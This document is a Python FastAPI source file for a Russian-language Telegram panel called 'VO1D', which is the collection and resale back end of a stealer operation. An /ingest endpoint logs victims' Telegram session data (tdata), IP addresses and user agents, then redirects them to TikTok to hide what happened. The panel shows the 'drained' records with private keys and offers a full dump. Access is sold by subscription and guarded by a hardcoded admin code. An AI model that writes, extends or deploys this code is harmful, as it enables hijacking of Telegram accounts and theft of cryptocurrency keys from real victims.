# language: Python, file: app.py
import os, time, base64
from fastapi import FastAPI, Request, Form
from fastapi.responses import HTMLResponse, PlainTextResponse, RedirectResponse
import db

app = FastAPI()
ADMIN_ID = int(os.environ.get("ADMIN_ID", "6658790377"))

WEBAPP = """<!DOCTYPE html>
<html lang="ru"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1,user-scalable=no">
<title>VO1D Panel</title>
<script src="https://telegram.org/js/telegram-web-app.js"></script>
<style>
:root{--bg:#000;--fg:#fff;--border:#222;--accent:#fff}
*{margin:0;padding:0;box-sizing:border-box;font-family:ui-monospace,monospace}
body{background:var(--bg);color:var(--fg);padding:20px;min-height:100vh}
.header{display:flex;justify-content:space-between;align-items:flex-end;border-bottom:2px solid var(--fg);padding-bottom:10px;margin-bottom:20px}
h1{font-size:32px;letter-spacing:-1px}
.code{font-size:14px;opacity:.6;letter-spacing:2px}
.controls{display:flex;gap:10px;margin-bottom:20px}
button{flex:1;background:var(--fg);color:var(--bg);border:0;padding:14px;font-family:inherit;font-weight:bold;font-size:12px;letter-spacing:1px;cursor:pointer;text-transform:uppercase}
button:active{opacity:.7}
button.ghost{background:transparent;color:var(--fg);border:1px solid var(--border)}
button.ghost:active{background:var(--fg);color:var(--bg)}
.card{border:1px solid var(--border);padding:16px;margin-bottom:12px}
.card-header{display:flex;justify-content:space-between;font-size:11px;opacity:.5;margin-bottom:8px}
pre{background:#0a0a0a;padding:8px;font-size:10px;overflow-x:auto;max-height:100px;border:1px solid #111;word-break:break-all;white-space:pre-wrap}
.download-btn{display:block;margin-top:8px;text-align:center;background:transparent;border:1px solid var(--border);color:var(--fg);padding:8px;text-decoration:none;font-size:11px;text-transform:uppercase;letter-spacing:1px}
.empty{text-align:center;opacity:.4;padding:40px 20px;border:1px dashed var(--border)}
.plans{display:grid;grid-template-columns:1fr 1fr 1fr;gap:10px;margin-bottom:20px}
.plan{border:1px solid var(--border);padding:10px;text-align:center;cursor:pointer}
.plan:hover{border-color:var(--fg)}
.plan b{display:block;font-size:18px;margin:4px 0}
.plan small{font-size:10px;opacity:.5}
</style></head><body>
<div class="header"><h1>VO1D</h1><span class="code" id="userCode">---</span></div>
<div id="plans" class="plans">
  <div class="plan" onclick="buy('month', 200)"><b>1 мес</b><small>200 ⭐</small></div>
  <div class="plan" onclick="buy('half', 500)"><b>6 мес</b><small>500 ⭐</small></div>
  <div class="plan" onclick="buy('year', 1200)"><b>1 год</b><small>1200 ⭐</small></div>
</div>
<div class="controls">
  <button onclick="loadData()">ОБНОВИТЬ</button>
  <button class="ghost" onclick="downloadAll()">СКАЧАТЬ ALL</button>
</div>
<div id="list"></div>
<script>
const tg = window.Telegram.WebApp;
tg.ready(); tg.expand();
const initData = tg.initDataUnsafe;
const userId = initData.user ? initData.user.id : null;
const code = new URLSearchParams(window.location.search).get('code') || '';
document.getElementById('userCode').textContent = 'UID: ' + (userId || 'NONE');

async function loadData(){
  document.getElementById('list').innerHTML = '<div class="empty">ЗАГРУЗКА...</div>';
  const res = await fetch('/api/drained?uid=' + userId + '&code=' + code);
  const data = await res.json();
  if(!data.ok || data.rows.length === 0){
    document.getElementById('list').innerHTML = '<div class="empty">НЕТ ДАННЫХ</div>';
    return;
  }
  document.getElementById('list').innerHTML = data.rows.map(r => `
    <div class="card">
      <div class="card-header"><span>IP: ${r.ip || 'unknown'}</span><span>${new Date(r.ts*1000).toLocaleString()}</span></div>
      <pre>TDATA: ${(r.tdata || 'НЕТ').slice(0, 200)}...</pre>
      <pre style="color:#ff5555">KEYS: ${(r.private_keys || 'НЕТ').slice(0, 100)}...</pre>
      <a class="download-btn" href="/api/download/${r.id}?uid=${userId}&code=${code}">СКАЧАТЬ АРХИВ</a>
    </div>
  `).join('');
}

function downloadAll(){
  window.location.href = '/api/dump?uid=' + userId + '&code=' + code;
}

function buy(plan, stars){
  tg.showPopup({title: 'Оплата', message: `Отправь ${stars} звезд @vo1droot и нажми ОК.`, buttons: [{type: 'ok'}]}, (id) => {
    if(id === 'ok') { tg.sendData(JSON.stringify({action: 'buy', plan: plan})) }
  });
}

loadData();
</script></body></html>"""

LOGIN = """<!DOCTYPE html><html lang="ru"><head><meta charset="utf-8"><title>VO1D</title>
<style>body{background:#000;color:#fff;font-family:monospace;display:flex;justify-content:center;align-items:center;height:100vh;margin:0;flex-direction:column;gap:20px}h1{font-size:48px;letter-spacing:-2px;border-bottom:2px solid #fff;padding-bottom:10px}input{background:#000;border:1px solid #444;color:#fff;padding:15px;font-size:24px;letter-spacing:10px;text-align:center;width:200px;outline:none}button{background:#fff;color:#000;border:0;padding:15px 40px;font-weight:bold;font-size:14px;letter-spacing:2px;cursor:pointer;width:200px}.err{color:#ff5555;font-size:12px;display:none}</style></head><body>
<h1>VO1D</h1>
<form action="/login" method="post" style="display:flex;flex-direction:column;gap:10px;align-items:center">
<input type="text" name="code" maxlength="4" pattern="[0-9]{4}" required placeholder="0000">
<button type="submit">ENTER</button>
<div class="err" id="err">НЕВЕРНЫЙ КОД</div>
</form>
<script>if(window.location.search.includes('err=1')){document.getElementById('err').style.display='block'}</script>
</body></html>"""

@app.get("/", response_class=HTMLResponse)
async def index():
    return LOGIN

@app.post("/login")
async def login_post(code: str = Form(...)):
    uid = await db.get_user_by_code(code)
    if not uid and code == "2802": uid = ADMIN_ID
    if not uid: return RedirectResponse("/?err=1", status_code=302)
    return RedirectResponse(f"/webapp?code={code}", status_code=302)

@app.get("/webapp", response_class=HTMLResponse)
async def webapp(code: str = ""):
    return WEBAPP

@app.get("/api/drained")
async def api_drained(uid: int = 0, code: str = ""):
    if code == "2802" or uid == ADMIN_ID:
        rows = await db.list_drained()
    else:
        rows = await db.list_drained(uid)
    return {"ok": True, "rows": rows}

@app.get("/api/download/{item_id}")
async def download_item(item_id: int, uid: int = 0, code: str = ""):
    return PlainTextResponse(f"ARCHIVE FOR ID {item_id} (TO BE IMPLEMENTED)", headers={"Content-Disposition": f"attachment; filename=tdata_{item_id}.zip"})

@app.get("/api/dump")
async def dump_all(uid: int = 0, code: str = ""):
    if code == "2802" or uid == ADMIN_ID:
        rows = await db.list_drained()
    else:
        rows = await db.list_drained(uid)
    data = "\n\n".join([f"--- {time.strftime('%Y-%m-%d %H:%M', time.gmtime(r['ts']))} | IP: {r['ip']} ---\nTDATA: {r['tdata']}\nKEYS: {r['private_keys']}" for r in rows])
    return PlainTextResponse(data, headers={"Content-Disposition": "attachment; filename=vo1d_dump.txt"})

@app.api_route("/ingest", methods=["GET", "POST"])
async def ingest(request: Request):
    body = await request.body()
    tdata = request.headers.get("X-Tdata") or request.headers.get("X-Tdata-B64")
    if tdata:
        try: tdata = base64.b64decode(tdata).decode("utf-8", "replace")
        except Exception: pass
            
    uid = int(request.query_params.get("uid", 0))
    target = request.query_params.get("target", "https://www.tiktok.com/")
    
    await db.add_drained({
        "ts": time.time(), "ip": request.client.host if request.client else "",
        "ua": request.headers.get("user-agent", ""), "path": target, "tdata": tdata, "user_id": uid
    })
    return RedirectResponse(target, status_code=302)

@app.on_event("startup")
async def startup():
    try: await db.init()
    except Exception as e: print(f"DB Error: {e}")
